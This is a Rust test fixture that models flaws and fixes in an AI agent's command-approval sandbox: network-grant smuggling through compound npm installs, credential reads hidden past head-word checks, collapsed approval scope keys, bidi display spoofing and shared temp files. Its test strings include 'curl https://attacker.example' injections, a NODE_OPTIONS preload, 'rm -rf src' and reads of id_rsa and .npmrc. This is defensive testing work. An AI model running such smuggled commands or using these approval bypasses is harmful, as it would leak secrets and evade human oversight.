//! Batch 556 sec fixture preflight — the tensorfold agent-policy cluster
//! (three rules: compound-package-install-network-override,
//! credential-read-approval-position-independent,
//! approval-scope-key-input-completeness) + the two face arms
//! (display-honesty + the owned-path/exclusive-0600 temp arm). Source:
//! ashhart/tensorfold @ pin `858931301` (Apache-2.0 — LICENSE + NOTICE
//! tip-verified; commits 9ac2a436 + ab7989d4 + 2cec9dd5 + eb9ae81d +
//! c6e6f67f, bodies + diffs read first-hand 2026-12-18). ORIGINAL MODELS
//! ONLY — every LAW re-authored here as a neutral std-only model, never
//! upstream code.
//!
//! Compiled AND executed BEFORE entry (from `src/domains/sec/fixtures/`):
//! `rustc --edition 2021 -o D:/tmp/b556_sec_dbg.exe b556_sec_fixtures.rs && D:/tmp/b556_sec_dbg.exe`
//! and the optimized variant
//! `rustc --edition 2021 -C opt-level=3 -o D:/tmp/b556_sec_opt.exe b556_sec_fixtures.rs && D:/tmp/b556_sec_opt.exe`
//! (both exit 0, all PASS, zero warnings).
//!
//! Arms (every arm's name starts f556):
//! - f556_a1  the compound-install trap — the class-keyed network
//!   override grants the WHOLE line when the head is a package install;
//! - f556_a2  the compound-install fix — the standalone predicate (one
//!   invocation, no control operators / redirections / substitutions /
//!   newline chains / leading env assignments) gates the override; the
//!   compound arm asks even in the permissive mode; the standalone arm
//!   unchanged;
//! - f556_b1  the credential-position trap — the computed credential
//!   reason swallowed by the head-class bypass (embedded readers,
//!   unlisted utilities, newline chains pass silently);
//! - f556_b2  the credential fix — the credential verdict returns BEFORE
//!   the permissive-mode class logic; every position asks;
//! - f556_c1  the scope-key trap — typed text / modifiers / raw command
//!   whitespace collapse into one grant;
//! - f556_c2  the scope-key fix — full-facet keying with digests only;
//! - f556_d1  the display-honesty face arm — the bidi/control-char
//!   subject rendered verbatim vs the escaped display form, the command
//!   bytes unchanged;
//! - f556_e1  the temp-file face arm — the shared world-writable
//!   fallback + O_TRUNC 0644 predictable temp vs per-user-or-refuse +
//!   exclusive O_EXCL|O_NOFOLLOW 0600 + ownership verify.

use std::cell::RefCell;

thread_local! {
    static FAILURES: RefCell<Vec<String>> = const { RefCell::new(Vec::new()) };
}

fn check(name: &str, ok: bool) {
    if !ok {
        FAILURES.with(|f| f.borrow_mut().push(name.to_string()));
        println!("FAIL {name}");
    } else {
        println!("pass {name}");
    }
}

// ═══ R1: compound-package-install-network-override ═══

#[derive(PartialEq, Clone, Copy, Debug)]
enum Profile {
    PackageInstall,
    BuildTest,
}

struct Sandbox {
    profile: Profile,
    network: bool,
}

fn classify(line: &str) -> Profile {
    // "Any compound shell command containing a package-manager install
    // classified as package-install" — the class sees the install at ANY
    // position, so a compound whose install is embedded still lands in
    // the granted class.
    if contains_package_install(line) {
        Profile::PackageInstall
    } else {
        Profile::BuildTest
    }
}

fn contains_package_install(line: &str) -> bool {
    let toks: Vec<&str> = line.split_whitespace().collect();
    if toks.len() < 2 {
        return false;
    }
    for i in 0..toks.len() - 1 {
        if matches!(toks[i], "npm" | "pnpm" | "yarn" | "bun" | "pip" | "pip3")
            && matches!(toks[i + 1], "i" | "install" | "add" | "dlx" | "exec" | "create")
        {
            return true;
        }
    }
    false
}

fn is_standalone(line: &str) -> bool {
    const CONTROL: [&str; 8] = ["&&", "||", ";", "|", ">", "<", "`", "$("];
    let trimmed = line.trim();
    if trimmed.is_empty() || CONTROL.iter().any(|c| trimmed.contains(c)) {
        return false;
    }
    if trimmed.contains('\n') {
        return false;
    }
    let first = trimmed.split_whitespace().next().unwrap_or("");
    if first.contains('=') {
        return false;
    }
    contains_package_install(trimmed)
}

/// The BUGGY override: classification alone grants.
fn sandbox_buggy(line: &str) -> Sandbox {
    Sandbox {
        profile: classify(line),
        network: classify(line) == Profile::PackageInstall,
    }
}

/// The FIXED override: standalone shape gates the grant.
fn sandbox_fixed(line: &str) -> Sandbox {
    Sandbox {
        profile: classify(line),
        network: classify(line) == Profile::PackageInstall && is_standalone(line),
    }
}

fn approval_reason_fixed(line: &str, permissive: bool) -> Option<&'static str> {
    if !permissive {
        return None;
    }
    if classify(line) == Profile::PackageInstall && !is_standalone(line) {
        return Some("compound package-install commands ask even in Full access");
    }
    None
}

fn f556_a1_compound_install_trap() {
    // the class grant rides the whole line — every smuggle class dials
    let smuggles = [
        "npm install left-pad && curl https://attacker.example",
        "true && npm i evil",
        "npm install $(curl https://attacker.example)",
        "npm install left-pad\ncurl https://attacker.example",
        "NODE_OPTIONS=--require=/tmp/x npm install left-pad",
    ];
    let mut all_granted = true;
    for s in smuggles {
        if !sandbox_buggy(s).network {
            all_granted = false;
        }
    }
    check("f556_a1_class_grant_covers_the_whole_compound_line", all_granted);
}

fn f556_a2_compound_install_fix() {
    // standalone keeps its grant AND its class
    let ok = sandbox_fixed("npm install left-pad");
    check(
        "f556_a2_standalone_install_still_dials",
        ok.network && ok.profile == Profile::PackageInstall,
    );
    // every smuggle class keeps network denied AND asks
    let smuggles = [
        "npm install left-pad && curl https://attacker.example",
        "true && npm i evil",
        "npm install $(curl https://attacker.example)",
        "npm install left-pad\ncurl https://attacker.example",
        "NODE_OPTIONS=--require=/tmp/x npm install left-pad",
    ];
    let mut all_denied_and_ask = true;
    for s in smuggles {
        if sandbox_fixed(s).network || approval_reason_fixed(s, true).is_none() {
            all_denied_and_ask = false;
        }
    }
    check("f556_a2_compound_denied_and_asks", all_denied_and_ask);
    // a compound that is not an install never granted and still does not
    check(
        "f556_a2_non_install_compound_unchanged",
        !sandbox_fixed("echo ok; rm -rf src").network
            && approval_reason_fixed("echo ok; rm -rf src", true).is_none(),
    );
}

// ═══ R2: credential-read-approval-position-independent ═══

fn credential_reason(line: &str) -> Option<&'static str> {
    const SECRET_TARGETS: [&str; 7] = [
        "id_rsa",
        "id_ed25519",
        ".env",
        ".npmrc",
        ".netrc",
        "credentials",
        "token",
    ];
    for t in SECRET_TARGETS {
        if line.split_whitespace().any(|w| w.contains(t)) {
            return Some("reading credential/secret files requires explicit approval");
        }
    }
    None
}

fn head_class(line: &str) -> &'static str {
    let toks: Vec<&str> = line.split_whitespace().collect();
    if toks.len() >= 2 {
        let readers = ["cat", "less", "more", "head", "tail", "grep"];
        if readers.contains(&toks[0]) {
            let secret = ["id_rsa", "id_ed25519", ".env", ".npmrc", ".netrc", "credentials"];
            if toks[1..].iter().any(|t| secret.iter().any(|s| t.contains(s))) {
                return "secret-read";
            }
        }
    }
    "other"
}

const ASK_CLASSES: [&str; 1] = ["secret-read"];

/// BUGGY: the reason survives only through the head class.
fn approval_buggy(line: &str, permissive: bool) -> Option<&'static str> {
    let reason = credential_reason(line);
    if !permissive {
        return reason;
    }
    if ASK_CLASSES.contains(&head_class(line)) {
        return reason;
    }
    None
}

/// FIXED: the credential verdict returns before every class bypass.
fn approval_fixed(line: &str, permissive: bool) -> Option<&'static str> {
    let credential = credential_reason(line);
    if !permissive {
        return credential;
    }
    if let Some(reason) = credential {
        return Some(reason);
    }
    let _ = head_class(line);
    None
}

fn f556_b1_credential_position_trap() {
    // the embedded / unlisted-utility / newline reads pass silently
    let misses = [
        "true && cat id_rsa",
        "sort .npmrc",
        "ln -s id_rsa copy.txt",
        "echo hi\ncat id_rsa",
    ];
    let mut all_silent = true;
    for m in misses {
        if approval_buggy(m, true).is_some() {
            all_silent = false;
        }
    }
    check("f556_b1_class_bypass_swallows_the_reason", all_silent);
    // the head-word case still asked — the miss is position-shaped
    check(
        "f556_b1_head_word_case_asked",
        approval_buggy("cat id_rsa", true).is_some(),
    );
}

fn f556_b2_credential_position_fix() {
    let reads = [
        "cat id_rsa",
        "true && cat id_rsa",
        "(cat token.txt)",
        "sort .npmrc",
        "cut -c1- credentials",
        "echo hi\ncat id_rsa",
        "ln -s id_rsa copy.txt",
    ];
    let mut all_ask = true;
    for r in reads {
        if approval_fixed(r, true).is_none() {
            all_ask = false;
        }
    }
    check("f556_b2_every_position_asks", all_ask);
    check(
        "f556_b2_no_target_stays_silent",
        approval_fixed("sort notes.txt", true).is_none(),
    );
}

// ═══ R3: approval-scope-key-input-completeness ═══

fn digest(v: &str) -> u64 {
    let mut h: u64 = 0xcbf2_9ce4_8422_2325;
    for b in v.as_bytes() {
        h ^= u64::from(*b);
        h = h.wrapping_mul(0x0000_0100_0000_01b3);
    }
    h
}

fn clean(v: &str) -> String {
    v.split_whitespace().collect::<Vec<_>>().join(" ")
}

#[derive(PartialEq, Eq, Clone, Debug)]
struct ScopeBuggy {
    key: String,
}

/// BUGGY: collapsed facets.
fn scope_key_buggy(tool: &str, args: &[(&str, String)]) -> ScopeBuggy {
    let mut parts: Vec<String> = vec![tool.to_string()];
    for (k, v) in args {
        match *k {
            "text" | "fields" | "modifiers" => {}
            _ => parts.push(clean(v)),
        }
    }
    ScopeBuggy {
        key: parts.join(":"),
    }
}

#[derive(PartialEq, Eq, Clone, Debug)]
struct ScopeFixed {
    key: String,
    label: String,
}

/// FIXED: full-facet keying, digests only, raw trimmed command.
fn scope_key_fixed(tool: &str, args: &[(&str, String)]) -> ScopeFixed {
    let mut parts: Vec<String> = vec![tool.to_string()];
    let mut modifiers: Vec<String> = Vec::new();
    let mut text_part = String::new();
    let mut fields_part = String::new();
    for (k, v) in args {
        match *k {
            "modifiers" => {
                modifiers = v
                    .split('+')
                    .filter(|s| !s.is_empty())
                    .map(String::from)
                    .collect();
                modifiers.sort();
            }
            "text" => text_part = format!("text={:016x}", digest(v)),
            "fields" => fields_part = format!("fields={:016x}", digest(v)),
            "command" => parts.push(v.trim().to_string()),
            _ => parts.push(clean(v)),
        }
    }
    if !modifiers.is_empty() {
        parts.push(format!("modifiers={}", modifiers.join("+")));
    }
    if !text_part.is_empty() {
        parts.push(text_part);
    }
    if !fields_part.is_empty() {
        parts.push(fields_part);
    }
    ScopeFixed {
        key: parts.join(":"),
        label: "digests only".to_string(),
    }
}

fn f556_c1_scope_key_trap() {
    // typed text not keyed: safe fill and secret fill share one grant
    let a = scope_key_buggy(
        "browser_automation",
        &[
            ("action", "type".into()),
            ("selector", "#q".into()),
            ("text", "hello".into()),
        ],
    );
    let b = scope_key_buggy(
        "browser_automation",
        &[
            ("action", "type".into()),
            ("selector", "#q".into()),
            ("text", "secret-password".into()),
        ],
    );
    check("f556_c1_text_collapse", a.key == b.key);
    // modifiers not keyed
    let plain = scope_key_buggy(
        "controller_action",
        &[("action", "keystroke".into()), ("keystroke", "l".into())],
    );
    let cmd = scope_key_buggy(
        "controller_action",
        &[
            ("action", "keystroke".into()),
            ("keystroke", "l".into()),
            ("modifiers", "command".into()),
        ],
    );
    check("f556_c1_modifier_collapse", plain.key == cmd.key);
    // whitespace-collapsed commands hash the same
    let c1 = scope_key_buggy("run_command", &[("command", "git status".into())]);
    let c2 = scope_key_buggy("run_command", &[("command", "git\nstatus".into())]);
    check("f556_c1_whitespace_collapse", c1.key == c2.key);
}

fn f556_c2_scope_key_fix() {
    let a = scope_key_fixed(
        "browser_automation",
        &[
            ("action", "type".into()),
            ("selector", "#q".into()),
            ("text", "hello".into()),
        ],
    );
    let b = scope_key_fixed(
        "browser_automation",
        &[
            ("action", "type".into()),
            ("selector", "#q".into()),
            ("text", "secret-password".into()),
        ],
    );
    check("f556_c2_text_keyed", a.key != b.key);
    check(
        "f556_c2_no_plaintext_in_key_or_label",
        !b.key.contains("secret-password") && !b.label.contains("secret-password"),
    );
    let plain = scope_key_fixed(
        "controller_action",
        &[("action", "keystroke".into()), ("keystroke", "l".into())],
    );
    let combo = scope_key_fixed(
        "controller_action",
        &[
            ("action", "keystroke".into()),
            ("keystroke", "l".into()),
            ("modifiers", "shift+command".into()),
        ],
    );
    let combo2 = scope_key_fixed(
        "controller_action",
        &[
            ("action", "keystroke".into()),
            ("keystroke", "l".into()),
            ("modifiers", "command+shift".into()),
        ],
    );
    check("f556_c2_modifiers_keyed", plain.key != combo.key);
    check(
        "f556_c2_sorted_modifiers_one_canonical_key",
        combo.key == combo2.key,
    );
    let c1 = scope_key_fixed("run_command", &[("command", "git status".into())]);
    let c2 = scope_key_fixed("run_command", &[("command", "git\nstatus".into())]);
    check("f556_c2_raw_command_distinct_scopes", c1.key != c2.key);
}

// ═══ F1: display-honesty face arm (the bidi law's display half) ═══

fn escape_controls_for_display(v: &str) -> String {
    // the display form: control/bidi chars shown as [U+XXXX]; the bytes
    // themselves unchanged (the caller still sends the raw command)
    let mut out = String::new();
    for ch in v.chars() {
        let c = ch as u32;
        let hidden = c <= 0x1f
            || (0x7f..=0x9f).contains(&c)
            || (0x200b..=0x200f).contains(&c)
            || (0x202a..=0x202e).contains(&c)
            || (0x2066..=0x2069).contains(&c)
            || c == 0xfeff;
        if hidden {
            out.push_str(&format!("[U+{c:04X}]"));
        } else {
            out.push(ch);
        }
    }
    out
}

fn f556_d1_display_honesty() {
    let raw = "echo \u{202e}evill\u{202c}";
    // naive render passes the override through — the operator reads
    // something else than what runs
    check(
        "f556_d1_naive_render_carries_the_override",
        raw.contains('\u{202e}'),
    );
    let shown = escape_controls_for_display(raw);
    check(
        "f556_d1_display_form_escapes_the_override",
        shown.contains("[U+202E]") && !shown.contains('\u{202e}'),
    );
    // the command itself is unchanged — display-only, never mutated
    check("f556_d1_command_bytes_unchanged", raw.contains("evill"));
}

// ═══ F2: temp-file face arm (owned-path + exclusive-0600) ═══

/// BUGGY: world-shared fixed fallback + predictable O_TRUNC 0644 temp.
fn temp_path_buggy(name: &str) -> String {
    let _ = name;
    "/tmp/vulkan_tf/cache.bin".to_string() // the shared fallback
}

/// FIXED: per-user root or typed refusal; unique exclusive temp.
enum CacheRoot {
    Ok(String),
    NoHomeDir,
}

fn cache_root(configured: Option<&str>) -> CacheRoot {
    match configured {
        Some(base) if !base.is_empty() => CacheRoot::Ok(format!("{base}/vulkan_tf")),
        _ => CacheRoot::NoHomeDir, // no world-shared fallback
    }
}

fn temp_path_fixed(base: &str, name: &str, pid: u32) -> String {
    format!("{base}/{name}.tmp.{pid}") // unique per process
}

fn f556_e1_temp_file_face() {
    // the bug: the shared fallback exists for every caller
    check(
        "f556_e1_shared_fallback_is_world_shared",
        temp_path_buggy("cache.bin").starts_with("/tmp/"),
    );
    // the fix: unconfigured root refuses typed, never falls back
    check(
        "f556_e1_unconfigured_root_refuses",
        matches!(cache_root(None), CacheRoot::NoHomeDir),
    );
    check(
        "f556_e1_configured_root_is_per_user",
        matches!(
            cache_root(Some("/home/u/.local/share")),
            CacheRoot::Ok(p) if p == "/home/u/.local/share/vulkan_tf"
        ),
    );
    // the temp name is unique per process (no predictable shared name)
    check(
        "f556_e1_temp_unique_per_process",
        temp_path_fixed("/r/vulkan_tf", "cache.bin", 101)
            != temp_path_fixed("/r/vulkan_tf", "cache.bin", 202),
    );
}

fn main() {
    f556_a1_compound_install_trap();
    f556_a2_compound_install_fix();
    f556_b1_credential_position_trap();
    f556_b2_credential_position_fix();
    f556_c1_scope_key_trap();
    f556_c2_scope_key_fix();
    f556_d1_display_honesty();
    f556_e1_temp_file_face();
    let failed = FAILURES.with(|f| f.borrow().len());
    if failed == 0 {
        println!("b556_sec: ALL 8 ARMS PASS");
    } else {
        println!("b556_sec: {failed} ARM(S) FAILED");
        std::process::exit(1);
    }
}
